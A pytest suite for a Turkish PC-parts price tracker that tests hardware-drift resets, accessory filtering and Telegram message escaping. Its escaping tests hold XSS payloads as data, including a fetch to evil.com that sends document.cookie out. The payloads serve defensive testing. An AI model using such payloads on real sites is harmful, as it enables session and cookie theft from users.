"""
Adversarial Stress Test Suite — Challenger 2 (Empirical Verification)
Focus Areas:
1. Hardware Drift Edge Cases (High->Low, Low->High, Identical Price, Successive Resets, No Prior History)
2. Glitch & Sniping Immunity Against 20 Accessory Titles (Brackets, Risers, Filaments, Cables, Sleeves, Mounts, Stands)
3. Telegram HTML & URL Escaping / Injection Safety (<script>, quotes, onfocus, unclosed tags)
4. Network Isolation & Dry-Run Leak Prevention (Zero socket connections, conftest safety interceptor)
"""

from datetime import datetime
import html
import json
import re
import socket
from unittest.mock import MagicMock, patch
import pytest
import requests

from analytics import analyze_discount
from comparison_links import clean_search_query, generate_comparison_links
from database import Database
from hardware_parser import detect_hardware_drift, extract_hardware_spec
from main import PriceTrackerEngine, is_pure_cpu
from notifier import TelegramNotifier
from scrapers.base import ParsedProduct, is_accessory_for_category, is_valid_category_product
from telegram_bot import TelegramBotService


# ============================================================================
# Fixtures
# ============================================================================

@pytest.fixture
def isolated_db(tmp_path):
    """Provides an isolated SQLite Database instance for adversarial tests."""
    db_file = tmp_path / "adv_challenger2.db"
    db = Database(str(db_file))
    db.init_db()
    return db


@pytest.fixture
def mock_notifier():
    """Provides a dry_run=True TelegramNotifier with mock session."""
    session = MagicMock(spec=requests.Session)
    mock_resp = MagicMock()
    mock_resp.status_code = 200
    mock_resp.json.return_value = {"ok": True, "result": {"message_id": 88888}}
    mock_resp.text = '{"ok": true}'
    session.post.return_value = mock_resp
    session.get.return_value = mock_resp

    return TelegramNotifier(
        bot_token="123456789:ADV_TEST_TOKEN",
        chat_id="11223344",
        session=session,
        retry_delay=0.0,
        dry_run=True,
    )


# ============================================================================
# PART 1: Hardware Drift Edge Cases & Baseline Reset
# ============================================================================

class TestAdversarialHardwareDrift:
    """
    Stress-tests hardware drift under extreme state transitions:
    - Drift from high price to low price (downgrade)
    - Drift from low price to high price (upgrade)
    - Drift with identical price but new hardware spec
    - Drift on a newly inserted product with zero prior history
    - Successive multiple drifts (A -> B -> C -> D)
    - Verification that subsequent price drops evaluate ONLY against the new baseline
    """

    def test_drift_downgrade_high_to_low_purges_history_and_resets_baseline(self, isolated_db):
        url = "https://www.itopya.com/omega-pc"
        prod, _, _ = isolated_db.upsert_product(
            url=url,
            title="Omega Gaming PC - RTX 5080 / Ryzen 7 7800X3D",
            store="İtopya",
            normal_price=85000.0,
            hardware_spec={"gpu": "RTX 5080", "cpu": "Ryzen 7 7800X3D", "ram": "32GB", "ssd": "2TB"},
            category="Hazır Sistem",
        )
        prod_id = prod["id"]

        # Add 3 historical price points at 85k, 83k, 81k
        with isolated_db._get_connection() as conn:
            conn.execute("INSERT INTO price_history (product_id, price, campaign_name) VALUES (?, ?, ?)", (prod_id, 83000.0, "Indirim 1"))
            conn.execute("INSERT INTO price_history (product_id, price, campaign_name) VALUES (?, ?, ?)", (prod_id, 81000.0, "Indirim 2"))
            conn.commit()

        assert len(isolated_db.get_product_history(prod_id)) == 3

        # Downgrade drift to RTX 5060 at 45,000 TL
        new_spec = {"gpu": "RTX 5060", "cpu": "Ryzen 5 7500F", "ram": "16GB", "ssd": "512GB"}
        new_title = "Omega Gaming PC - RTX 5060 / Ryzen 5 7500F"

        success = isolated_db.update_hardware_spec(
            url=url,
            spec=new_spec,
            reset_lowest=True,
            new_price=45000.0,
            new_title=new_title,
        )
        assert success is True

        p_after = isolated_db.get_product_by_id(prod_id)
        assert p_after["title"] == new_title
        assert p_after["current_price"] == 45000.0
        assert p_after["lowest_price"] == 45000.0

        history = isolated_db.get_product_history(prod_id)
        assert len(history) == 1
        assert history[0]["price"] == 45000.0
        assert history[0]["campaign_name"] == "DONANIM_GUNCELLEMESI_TABAN"

    def test_drift_upgrade_low_to_high_purges_history_and_resets_baseline(self, isolated_db):
        url = "https://gaming.gen.tr/ares-pc"
        prod, _, _ = isolated_db.upsert_product(
            url=url,
            title="Ares Gaming PC - RTX 5060 / Ryzen 5 7500F",
            store="GamingGen",
            normal_price=35000.0,
            hardware_spec={"gpu": "RTX 5060", "cpu": "Ryzen 5 7500F"},
            category="Hazır Sistem",
        )
        prod_id = prod["id"]

        with isolated_db._get_connection() as conn:
            conn.execute("INSERT INTO price_history (product_id, price, campaign_name) VALUES (?, ?, ?)", (prod_id, 32000.0, "Dip Fiyat"))
            conn.commit()

        # Upgrade drift: store re-specs this same SKU URL to RTX 5090 at 95,000 TL
        new_spec = {"gpu": "RTX 5090", "cpu": "Ryzen 7 9800X3D"}
        new_title = "Ares Gaming PC - RTX 5090 / Ryzen 7 9800X3D"

        success = isolated_db.update_hardware_spec(
            url=url,
            spec=new_spec,
            reset_lowest=True,
            new_price=95000.0,
            new_title=new_title,
        )
        assert success is True

        p_after = isolated_db.get_product_by_id(prod_id)
        assert p_after["title"] == new_title
        assert p_after["current_price"] == 95000.0
        # CRITICAL: lowest_price MUST NOT remain 32,000 TL or 35,000 TL! It must be reset to 95,000 TL!
        assert p_after["lowest_price"] == 95000.0

        history = isolated_db.get_product_history(prod_id)
        assert len(history) == 1
        assert history[0]["price"] == 95000.0
        assert history[0]["campaign_name"] == "DONANIM_GUNCELLEMESI_TABAN"

    def test_drift_identical_price_different_spec_purges_history_and_resets_baseline(self, isolated_db):
        url = "https://tebilon.com/titan-pc"
        prod, _, _ = isolated_db.upsert_product(
            url=url,
            title="Titan PC - RTX 4070 Ti / i7 14700F",
            store="Tebilon",
            normal_price=55000.0,
            hardware_spec={"gpu": "RTX 4070 Ti", "cpu": "Intel Core i7 14700F"},
            category="Hazır Sistem",
        )
        prod_id = prod["id"]

        with isolated_db._get_connection() as conn:
            conn.execute("INSERT INTO price_history (product_id, price, campaign_name) VALUES (?, ?, ?)", (prod_id, 52000.0, "Eski Dip"))
            conn.commit()

        # Store keeps price identical (55,000 TL) but swaps components to RX 7900 XT and Ryzen 7 7700
        new_spec = {"gpu": "RX 7900 XT", "cpu": "Ryzen 7 7700"}
        new_title = "Titan PC - RX 7900 XT / Ryzen 7 7700"

        # Check drift detector directly
        old_spec = {"gpu": "RTX 4070 Ti", "cpu": "Intel Core i7 14700F"}
        is_drift, changes = detect_hardware_drift(old_spec, new_spec)
        assert is_drift is True
        assert len(changes) == 2

        success = isolated_db.update_hardware_spec(
            url=url,
            spec=new_spec,
            reset_lowest=True,
            new_price=55000.0,
            new_title=new_title,
        )
        assert success is True

        p_after = isolated_db.get_product_by_id(prod_id)
        assert p_after["title"] == new_title
        assert p_after["current_price"] == 55000.0
        assert p_after["lowest_price"] == 55000.0

        history = isolated_db.get_product_history(prod_id)
        assert len(history) == 1
        assert history[0]["price"] == 55000.0
        assert history[0]["campaign_name"] == "DONANIM_GUNCELLEMESI_TABAN"

    def test_drift_on_product_with_no_prior_history(self, isolated_db):
        url = "https://sinerji.gen.tr/fresh-pc"
        prod, _, _ = isolated_db.upsert_product(
            url=url,
            title="Fresh PC - RTX 4060",
            store="Sinerji",
            normal_price=28000.0,
            hardware_spec={"gpu": "RTX 4060"},
            category="Hazır Sistem",
        )
        prod_id = prod["id"]

        # Manually clear price_history to test missing history resilience
        with isolated_db._get_connection() as conn:
            conn.execute("DELETE FROM price_history WHERE product_id = ?", (prod_id,))
            conn.commit()

        assert len(isolated_db.get_product_history(prod_id)) == 0

        # Trigger drift update
        new_spec = {"gpu": "RTX 4060 Ti"}
        success = isolated_db.update_hardware_spec(
            url=url,
            spec=new_spec,
            reset_lowest=True,
            new_price=31000.0,
            new_title="Fresh PC - RTX 4060 Ti",
        )
        assert success is True

        history = isolated_db.get_product_history(prod_id)
        assert len(history) == 1
        assert history[0]["price"] == 31000.0
        assert history[0]["campaign_name"] == "DONANIM_GUNCELLEMESI_TABAN"

    def test_multiple_successive_drifts_purges_history_cleanly_every_time(self, isolated_db):
        url = "https://incehesap.com/chameleon-pc"
        prod, _, _ = isolated_db.upsert_product(
            url=url,
            title="Chameleon PC - Spec A",
            store="İncehesap",
            normal_price=60000.0,
            hardware_spec={"gpu": "RTX 4070"},
            category="Hazır Sistem",
        )
        prod_id = prod["id"]

        specs_sequence = [
            ({"gpu": "RTX 4070 Super"}, 65000.0, "Chameleon PC - Spec B"),
            ({"gpu": "RTX 4060 Ti"}, 38000.0, "Chameleon PC - Spec C"),
            ({"gpu": "RTX 5080"}, 90000.0, "Chameleon PC - Spec D"),
            ({"gpu": "RTX 5070"}, 55000.0, "Chameleon PC - Spec E"),
        ]

        for spec, price, title in specs_sequence:
            success = isolated_db.update_hardware_spec(
                url=url,
                spec=spec,
                reset_lowest=True,
                new_price=price,
                new_title=title,
            )
            assert success is True

            # Verify history contains EXACTLY 1 row after every drift transition
            hist = isolated_db.get_product_history(prod_id)
            assert len(hist) == 1
            assert hist[0]["price"] == price
            assert hist[0]["campaign_name"] == "DONANIM_GUNCELLEMESI_TABAN"

            p = isolated_db.get_product_by_id(prod_id)
            assert p["current_price"] == price
            assert p["lowest_price"] == price
            assert p["title"] == title

    def test_subsequent_price_drop_after_drift_evaluates_only_against_new_baseline(self, isolated_db, tmp_path, mock_notifier):
        config_file = tmp_path / "config_subsequent.yaml"
        config_file.write_text("telegram:\n  bot_token: ''\n  chat_id: ''\npriority_keywords: []\ntarget_alerts: []\ncategories: []\nproducts: []\n", encoding="utf-8")
        db_file = tmp_path / "subsequent.db"
        engine = PriceTrackerEngine(config_path=str(config_file), db_path=str(db_file))
        engine.notifier = mock_notifier
        engine.is_baseline_run = False
        stats = {"price_drops": 0, "new_products": 0, "restocks": 0, "scanned_products": 0}

        # Step 1: Initial PC at 70,000 TL with RTX 4080
        p1 = ParsedProduct(
            url="https://vatan.com/vatan-pro",
            title="Vatan Pro Gaming PC - RTX 4080 / Ryzen 7 7800X3D",
            normal_price=70000.0,
            is_in_stock=True,
        )
        engine._process_product(p1, category="Hazır Sistem", stats=stats, is_detail_page=True)
        engine._cycle_seen_prices.clear()

        # Step 2: Drift downgrade to RTX 4060 at 40,000 TL
        p2 = ParsedProduct(
            url="https://vatan.com/vatan-pro",
            title="Vatan Pro Gaming PC - RTX 4060 / Ryzen 5 7500F",
            normal_price=40000.0,
            is_in_stock=True,
        )
        engine._process_product(p2, category="Hazır Sistem", stats=stats, is_detail_page=True)
        # Drift must NOT be counted as price_drop!
        assert stats["price_drops"] == 0
        engine._cycle_seen_prices.clear()

        # Step 3: Legitimate price drop on the new RTX 4060 configuration from 40,000 TL to 34,000 TL (15% drop, 6000 TL saving)
        p3 = ParsedProduct(
            url="https://vatan.com/vatan-pro",
            title="Vatan Pro Gaming PC - RTX 4060 / Ryzen 5 7500F",
            normal_price=34000.0,
            is_in_stock=True,
        )
        engine._process_product(p3, category="Hazır Sistem", stats=stats, is_detail_page=True)

        # Now price_drops MUST increment for the legitimate drop
        assert stats["price_drops"] == 1

        # Check price drop notification
        drop_msgs = [m for m in mock_notifier.sent_messages if "Yeni:" in m.get("text", "") and "34.000 TL" in m.get("text", "")]
        assert len(drop_msgs) == 1
        msg_text = drop_msgs[0]["text"]
        # Must show old price as 40,000 TL, NEVER 70,000 TL!
        assert "40.000 TL" in msg_text
        assert "70.000 TL" not in msg_text

    def test_drift_spec_variations_edge_cases(self):
        # 1. Old spec empty or None -> No drift
        assert detect_hardware_drift(None, {"gpu": "RTX 4090"}) == (False, [])
        assert detect_hardware_drift({}, {"gpu": "RTX 4090"}) == (False, [])
        assert detect_hardware_drift({"ram": "16GB"}, {"gpu": "RTX 4090"}) == (False, [])

        # 2. RAM-only drift
        old_ram = {"gpu": "RTX 4070", "cpu": "Ryzen 5 7600", "ram": "16GB DDR5"}
        new_ram = {"gpu": "RTX 4070", "cpu": "Ryzen 5 7600", "ram": "32GB DDR5"}
        d_ram, c_ram = detect_hardware_drift(old_ram, new_ram)
        assert d_ram is True
        assert any("RAM:" in c for c in c_ram)

        # 3. SSD-only drift
        old_ssd = {"gpu": "RTX 4070", "cpu": "Ryzen 5 7600", "ssd": "512GB SSD"}
        new_ssd = {"gpu": "RTX 4070", "cpu": "Ryzen 5 7600", "ssd": "1TB NVMe SSD"}
        d_ssd, c_ssd = detect_hardware_drift(old_ssd, new_ssd)
        assert d_ssd is True
        assert any("SSD:" in c for c in c_ssd)

        # 4. Completely identical spec -> No drift
        same_spec = {"gpu": "RTX 4070", "cpu": "Ryzen 5 7600", "ram": "16GB", "ssd": "1TB"}
        assert detect_hardware_drift(same_spec, dict(same_spec)) == (False, [])


# ============================================================================
# PART 2: Glitch & Sniping Immunity Against 20 Accessory Titles
# ============================================================================

class TestAdversarialGlitchAccessoryImmunity:
    """
    Stress-tests 20 different accessory titles containing high-profile GPU, CPU,
    or Monitor keywords (brackets, risers, filaments, cables, sleeves, mounts, stands).
    Verifies:
    1. is_accessory_for_category correctly identifies all 20 as accessories.
    2. engine.is_qualified_discount rejects all 20 from price drops and glitch alerts,
       even when simulated with massive 80% price collapses.
    3. Target sniping engine triggers ZERO false target alerts across all 20 accessories.
    4. Database peer benchmark & cross store price matching reject all 20 accessories.
    """

    TWENTY_ACCESSORIES = [
        # (title, category, simulated_old_price, simulated_new_price)
        ("Asus ROG Herculx Ekran Kartı Tutucu Stand (RTX 4090 Uyumlu A-RGB Destek)", "Ekran Kartı", 2200.0, 450.0),
        ("Cooler Master Universal Dikey Ekran Kartı Tutucu Kit V3 Riser Kablo RTX 4080", "Ekran Kartı", 2800.0, 600.0),
        ("Lian Li GB-001 Anti-Sag Ekran Kartı Destek Braketi RTX 4090 / 4080", "Ekran Kartı", 950.0, 190.0),
        ("DeepCool GH-01 A-RGB Ekran Kartı Destek Çıtası Holder RTX 4070 Ti Super", "Ekran Kartı", 850.0, 150.0),
        ("Thermaltake TT Premium PCIe 4.0 Extender Riser Kablo 300mm RX 7900 XTX", "Ekran Kartı", 3200.0, 750.0),
        ("EZDIY-FAB ARGB GPU Brace Ayarlanabilir Ekran Kartı Destek Aparatı RTX 4090", "Ekran Kartı", 1400.0, 300.0),
        ("CableMod Pro ModMesh 12VHPWR PCI-e Kablo Uzatma RTX 4090 / RTX 4080", "Ekran Kartı", 1800.0, 400.0),
        ("Corsair Premium Modüler Type-4 Gen-4 12VHPWR Güç Kablosu RTX 4080", "Ekran Kartı", 1600.0, 350.0),
        ("Paugge Ultra Sertifikalı HDMI 2.1 8K Örgülü Kablo 2m RTX 4090 ve RX 7900 XTX", "Ekran Kartı", 750.0, 120.0),
        ("Creality Hyper Series PLA 1.75mm 1Kg Filament 3D Yazıcı RTX 4090 Figür Baskı", "Ekran Kartı", 800.0, 180.0),
        ("Barrow Full Coverage Su Bloğu ve Arka Plaka Backplate RTX 4090 FE", "Ekran Kartı", 6500.0, 1200.0),
        ("North Bayou NB F80 Amortisörlü Gazlı Monitör Kolu 17-30 inç Gaming Monitor", "Monitör", 1950.0, 390.0),
        ("Ergoflex Dual Çiftli Amortisörlü Masa Bağlantı Monitör Standı VESA Gaming Monitor", "Monitör", 3100.0, 650.0),
        ("Paugge Vesa Sertifikalı Displayport 1.4 DP Kablosu 2m 240Hz Gaming Monitor", "Monitör", 650.0, 150.0),
        ("Ugreen 8K 60Hz DisplayPort to DisplayPort Kablo Gaming Monitor Uyumlu", "Monitör", 550.0, 99.0),
        ("North Bayou NB G40 Ağır Hizmet Tipi Monitör Kolu 40 inç Gaming Monitor", "Monitör", 2900.0, 580.0),
        ("Thermalright ASF-Black AM5 Bükülme Önleyici CPU Kontak Çerçevesi Ryzen 7 7800X3D", "İşlemci", 750.0, 150.0),
        ("Noctua NT-H2 3.5g Termal Macun ve Temizleme Mendili Ryzen 7 7800X3D / 9800X3D", "İşlemci", 600.0, 120.0),
        ("Arctic MX-6 4g Yüksek Performanslı Termal Macun Ryzen 7 7800X3D Uyumlu", "İşlemci", 450.0, 89.0),
        ("Dark Freezer X123 Kule Tipi İşlemci Soğutucu Montaj Braketi AM5 Ryzen 7 7800X3D", "İşlemci", 500.0, 95.0),
    ]

    def test_twenty_accessory_titles_are_detected_as_accessories(self):
        assert len(self.TWENTY_ACCESSORIES) == 20
        for title, category, _, _ in self.TWENTY_ACCESSORIES:
            is_acc = is_accessory_for_category(title, category)
            assert is_acc is True, f"Failed to identify as accessory: '{title}' under category '{category}'"

    def test_twenty_accessory_titles_rejected_from_discount_qualification_even_with_massive_price_crashes(self, tmp_path):
        config_file = tmp_path / "config_acc_glitch.yaml"
        config_file.write_text("telegram:\n  bot_token: ''\n  chat_id: ''\npriority_keywords: []\ntarget_alerts: []\ncategories: []\nproducts: []\n", encoding="utf-8")
        db_file = tmp_path / "acc_glitch.db"
        engine = PriceTrackerEngine(config_path=str(config_file), db_path=str(db_file))

        for title, category, old_p, new_p in self.TWENTY_ACCESSORIES:
            is_qual, is_vip = engine.is_qualified_discount(
                title=title,
                url=f"https://store.com/item-{hash(title)}",
                old_price=old_p,
                new_price=new_p,
                category=category,
            )
            # Even with massive >75% price crash and >1000 TL saving, accessories MUST NEVER qualify!
            assert is_qual is False, f"False discount qualified for accessory: '{title}' ({old_p} -> {new_p})"
            assert is_vip is False

    def test_twenty_accessory_titles_trigger_zero_target_sniping_alerts(self, tmp_path, mock_notifier):
        config_file = tmp_path / "config_sniping_adv.yaml"
        config_file.write_text("""
telegram:
  bot_token: ''
  chat_id: ''
priority_keywords: []
target_alerts:
  - keyword: "4090"
    max_price: 70000.0
    label: "RTX 4090 Hunter"
  - keyword: "4080"
    max_price: 50000.0
    label: "RTX 4080 Hunter"
  - keyword: "4070"
    max_price: 35000.0
    label: "RTX 4070 Hunter"
  - keyword: "7900"
    max_price: 40000.0
    label: "RX 7900 Hunter"
  - keyword: "7800x3d"
    max_price: 18000.0
    label: "Ryzen 7800X3D Hunter"
  - keyword: "9800x3d"
    max_price: 24000.0
    label: "Ryzen 9800X3D Hunter"
  - keyword: "monitor"
    max_price: 15000.0
    label: "Gaming Monitor Hunter"
categories: []
products: []
""", encoding="utf-8")
        db_file = tmp_path / "sniping_adv.db"
        engine = PriceTrackerEngine(config_path=str(config_file), db_path=str(db_file))
        engine.notifier = mock_notifier
        engine.ui = MagicMock()
        stats = {"price_drops": 0, "new_products": 0, "restocks": 0, "scanned_products": 0}

        for idx, (title, category, _, new_p) in enumerate(self.TWENTY_ACCESSORIES, 1):
            p = ParsedProduct(
                url=f"https://store.com/acc-{idx}",
                title=title,
                normal_price=new_p,
                is_in_stock=True,
            )
            engine._process_product(p, category=category, stats=stats, is_detail_page=True)

        target_messages = [
            m for m in mock_notifier.sent_messages
            if "HEDEF FİYAT ALARMI YAKALANDI" in m.get("text", "")
        ]
        # Absolutely zero target sniping alerts allowed for any of the 20 accessories!
        assert len(target_messages) == 0, f"False target alerts triggered: {[m['text'][:100] for m in target_messages]}"

    def test_twenty_accessory_titles_rejected_from_peer_benchmarking(self, isolated_db):
        # Insert authentic reference products in the database
        isolated_db.upsert_product(
            url="https://store.com/real-4090",
            title="MSI GeForce RTX 4090 Gaming X Slim 24GB",
            store="StoreA",
            normal_price=85000.0,
            category="Ekran Kartı",
        )
        isolated_db.upsert_product(
            url="https://store.com/real-4080",
            title="Gigabyte GeForce RTX 4080 Super Gaming OC 16GB",
            store="StoreA",
            normal_price=48000.0,
            category="Ekran Kartı",
        )
        isolated_db.upsert_product(
            url="https://store.com/real-7900",
            title="Sapphire Nitro+ AMD Radeon RX 7900 XTX 24GB",
            store="StoreA",
            normal_price=42000.0,
            category="Ekran Kartı",
        )

        for title, category, _, _ in self.TWENTY_ACCESSORIES:
            # Querying peer benchmark with an accessory MUST return None
            bench = isolated_db.find_peer_benchmark(title, category=category)
            assert bench is None, f"Accessory '{title}' should not have matched peer benchmark!"

    def test_twenty_accessory_titles_rejected_from_cross_store_matching(self, isolated_db):
        # Insert authentic cards across stores
        isolated_db.upsert_product(
            url="https://store1.com/real-4090",
            title="Palit GeForce RTX 4090 GameRock 24GB",
            store="Store1",
            normal_price=84000.0,
            category="Ekran Kartı",
        )
        isolated_db.upsert_product(
            url="https://store2.com/real-4080",
            title="Zotac Gaming GeForce RTX 4080 Trinity 16GB",
            store="Store2",
            normal_price=46000.0,
            category="Ekran Kartı",
        )

        # Cross store search from an accessory must return empty list
        for title, category, _, _ in self.TWENTY_ACCESSORIES:
            matches = isolated_db.find_cross_store_prices(title, current_store="StoreX", category=category)
            # Must not return real graphics cards for an accessory query
            for m in matches:
                assert "RTX 4090 GameRock" not in m["title"]
                assert "RTX 4080 Trinity" not in m["title"]


# ============================================================================
# PART 3: Telegram URL & HTML Escaping / Injection Safety
# ============================================================================

class TestAdversarialTelegramHtmlAndUrlEscaping:
    """
    Stress-tests Telegram message formatting and bot commands with adversarial payloads:
    - URLs with <script>, quotes, onfocus, unclosed tags, and query injection
    - Titles and store names with raw HTML tags
    - Safely truncating long HTML strings without breaking open tags
    - Deal inline keyboard URLs with attack vectors
    """

    ADVERSARIAL_URLS = [
        'https://store.com/item?id=42&search="test"&attack=<script>alert(1)</script>',
        'https://store.com/item?x=" onfocus="fetch(\'http://evil.com?c=\'+document.cookie)',
        'https://store.com/item?a=1&b=2&c=<img src=x onerror=alert(1)>&q=\'test\'',
        'https://store.com/path/to/"quoted"/item?ref=<b>bold</b>',
        'https://store.com/product/12345?name=test&empty=&redirect=javascript:alert(1)',
    ]

    def test_malicious_urls_in_format_price_drop_message(self, mock_notifier):
        for malicious_url in self.ADVERSARIAL_URLS:
            prod = {
                "id": 999,
                "title": 'Malicious "Test" <script>alert("Title")</script>',
                "url": malicious_url,
                "store": 'Evil <Store> & Co "Special"',
                "category": "Ekran Kartı",
            }
            msg = mock_notifier.format_price_drop_message(
                product=prod,
                old_price=30000.0,
                new_price=20000.0,
            )

            # Assert raw unescaped script / img tags are NOT present in output
            assert "<script>" not in msg
            assert "</script>" not in msg
            assert "<img src" not in msg
            assert '<Store>' not in msg

            # Assert URL attribute quotes are escaped
            assert 'href="https://store.com' in msg or 'href="https&#x27;' in msg
            # Check href does not contain raw double quotes that break tag boundaries
            assert not re.search(r'href="[^"]*"[^>]*"[^"]*"', msg)

    def test_malicious_urls_in_send_hardware_drift(self, mock_notifier):
        malicious_url = 'https://vatan.com/drift?attack=<script>alert(1)</script>&target=" onfocus="alert(2)'
        prod = {
            "id": 888,
            "title": 'Drift PC <script>alert(1)</script>',
            "url": malicious_url,
            "store": 'Vatan <Bilgisayar>',
            "category": "Hazır Sistem",
        }
        res = mock_notifier.send_hardware_drift(
            product=prod,
            old_spec={"gpu": "RTX 4080 <old>"},
            new_spec={"gpu": "RTX 4060 <new>"},
            changes=['Ekran Kartı: RTX 4080 <old> ➔ RTX 4060 <new>'],
            new_price=35000.0,
            old_price=60000.0,
        )
        assert res is True
        sent_drift = [m for m in mock_notifier.sent_messages if "HAZIR SİSTEM PARÇA DEĞİŞİMİ TESPİT EDİLDİ" in m.get("text", "")][0]
        text = sent_drift["text"]
        assert "<script>" not in text
        assert "<old>" not in text
        assert "<new>" not in text
        assert "&lt;old&gt;" in text
        assert "&lt;new&gt;" in text

    def test_malicious_urls_in_send_target_hit(self, mock_notifier):
        malicious_url = 'https://itopya.com/target?q="><script>alert(1)</script>'
        prod = {
            "id": 777,
            "title": 'Target PC <b onmouseover="alert(1)">Exploit</b>',
            "url": malicious_url,
            "store": 'İtopya "Pazaryeri"',
            "category": "Hazır Sistem",
            "current_price": 25000.0,
            "hardware_spec": {"gpu": "RTX 4060 <spec>", "cpu": "Ryzen 5 7500F <cpu>"},
        }
        rule = {"keyword": "4060", "max_price": 30000.0, "label": '4060 <Hunter> "Avcı"'}

        res = mock_notifier.send_target_hit(product=prod, target_rule=rule)
        assert res is True
        sent_hit = [m for m in mock_notifier.sent_messages if "HEDEF FİYAT ALARMI YAKALANDI" in m.get("text", "")][0]
        text = sent_hit["text"]
        assert "<script>" not in text
        assert "<Hunter>" not in text
        assert "<spec>" not in text
        assert ("&lt;Hunter&gt;" in text or "&LT;HUNTER&GT;" in text or "&lt;HUNTER&gt;" in text)

    def test_telegram_bot_commands_with_malicious_html_and_xss_inputs(self, isolated_db, mock_notifier):
        bot = TelegramBotService(notifier=mock_notifier, db=isolated_db)
        authorized_chat = "11223344"

        # 1. /ara with XSS query
        resp_ara = bot.handle_message(authorized_chat, '/ara <script>alert("XSS")</script>')
        assert "<script>" not in resp_ara
        assert "&lt;script&gt;" in resp_ara

        # 2. /alarm with malicious label/keyword
        resp_alarm = bot.handle_message(authorized_chat, '/alarm <script>alert(1)</script> 50000')
        assert "<script>" not in resp_alarm
        assert "&lt;script&gt;" in resp_alarm

        # 3. /sil with XSS target
        resp_sil = bot.handle_message(authorized_chat, '/sil <script>alert("del")</script>')
        assert "<script>" not in resp_sil
        assert "&lt;script&gt;" in resp_sil

        # 4. /liste with maliciously stored product title & URL
        malicious_url = 'https://www.vatanbilgisayar.com/item?search=<script>alert("url")</script>&quote="test"'
        isolated_db.upsert_product(
            url=malicious_url,
            title='Injected Title <b onfocus="alert(1)">Bold</b> & Slashes /',
            store='Evil "Store" <XSS>',
            normal_price=10000.0,
        )
        resp_liste = bot.handle_message(authorized_chat, "/liste")
        assert "<script>" not in resp_liste
        assert '<XSS>' not in resp_liste
        assert '<b onfocus=' not in resp_liste

    def test_truncate_html_safely_balances_arbitrarily_cut_tags(self):
        # Construct deeply nested HTML string with various tags
        nested_html = "<b>Bold start <i>Italic text <s>Strikethrough <a href=\"https://test.com\">Link text</a> more strike</s> more italic</i> bold end</b>"

        # Test truncation at multiple cutoffs
        for cut_len in [40, 60, 80, 100]:
            truncated = TelegramNotifier._truncate_html_safely(nested_html, max_len=cut_len)
            # For each tag type, total open tags MUST equal total closing tags
            for tag in ["b", "i", "s", "a"]:
                open_count = len(re.findall(rf"<{tag}(?:\s+[^>]*)?>", truncated, re.IGNORECASE))
                close_count = len(re.findall(rf"</{tag}>", truncated, re.IGNORECASE))
                assert open_count == close_count, f"Unbalanced tag <{tag}> at max_len={cut_len}:\n{truncated}"


# ============================================================================
# PART 4: Network Isolation & Zero Leaks (Dry-Run Safety)
# ============================================================================

class TestAdversarialNetworkIsolationAndZeroLeaks:
    """
    Stress-tests that no real external HTTP/TCP requests leak to api.telegram.org
    or discord.com during any bot operation:
    1. dry_run=True captures all messages into sent_messages with zero network I/O.
    2. Absolute socket connection interceptor confirms 0 socket connections occur.
    3. tests/conftest.py monkeypatch catches and mocks any calls if dry_run was False.
    """

    def test_dry_run_notifier_makes_zero_network_calls(self):
        # Create a mock session where ANY call to .post or .get raises an exception
        bomb_session = MagicMock()
        bomb_session.post.side_effect = RuntimeError("NETWORK BOMB: Outgoing HTTP POST detected!")
        bomb_session.get.side_effect = RuntimeError("NETWORK BOMB: Outgoing HTTP GET detected!")

        notifier = TelegramNotifier(
            bot_token="FAKE_PROD_TOKEN_99999",
            chat_id="99999",
            session=bomb_session,
            dry_run=True,
        )
        assert notifier.is_configured() is True

        # Exercise all notification channels
        assert notifier.send_message("Test message") is True
        assert notifier.send_photo(photo_bytes=b"fake_image", caption="Test photo") is True
        assert notifier.send_price_drop(
            product={"id": 1, "title": "Test", "url": "https://vatan.com", "store": "Vatan"},
            old_price=1000.0,
            new_price=800.0,
        ) is True
        assert notifier.send_hardware_drift(
            product={"id": 1, "title": "Test", "url": "https://vatan.com", "store": "Vatan"},
            old_spec={"gpu": "4080"},
            new_spec={"gpu": "4060"},
            changes=["GPU changed"],
            new_price=30000.0,
        ) is True
        assert notifier.send_target_hit(
            product={"id": 1, "title": "Test", "url": "https://vatan.com", "store": "Vatan", "current_price": 20000.0},
            target_rule={"keyword": "test", "max_price": 25000.0},
        ) is True

        # Total 5 captured dry-run messages
        assert len(notifier.sent_messages) == 5

        # Verify that bomb_session.post and bomb_session.get were NEVER called
        bomb_session.post.assert_not_called()
        bomb_session.get.assert_not_called()

    def test_absolute_socket_block_during_dry_run_operations(self, monkeypatch):
        # Patch socket.socket.connect to raise RuntimeError if ANY raw TCP connection is attempted
        orig_connect = socket.socket.connect

        def guarded_connect(self, address):
            raise RuntimeError(f"RAW NETWORK LEAK DETECTED: socket connect to {address}")

        monkeypatch.setattr(socket.socket, "connect", guarded_connect)

        notifier = TelegramNotifier(
            bot_token="LEAK_TEST_TOKEN",
            chat_id="8888",
            dry_run=True,
        )
        # Calling send_message and send_photo must NOT attempt any raw TCP connection
        assert notifier.send_message("Guarded socket test") is True
        assert notifier.send_photo(photo_bytes=b"guarded_image", caption="Guarded") is True
        assert len(notifier.sent_messages) == 2

    def test_conftest_catches_outgoing_calls_if_dry_run_is_disabled(self):
        # Even if dry_run=False with a real-looking token, conftest.py monkeypatches requests.Session
        # to intercept api.telegram.org and return mock 200 without network access
        notifier = TelegramNotifier(
            bot_token="987654321:REAL_LOOKING_TELEGRAM_TOKEN_XYZ",
            chat_id="12345678",
            dry_run=False,
        )
        assert notifier.is_configured() is True

        # This call routes through requests.Session.post, intercepted safely by conftest.py
        result = notifier.send_message("<b>Conftest safety gate verification</b>")
        assert result is True
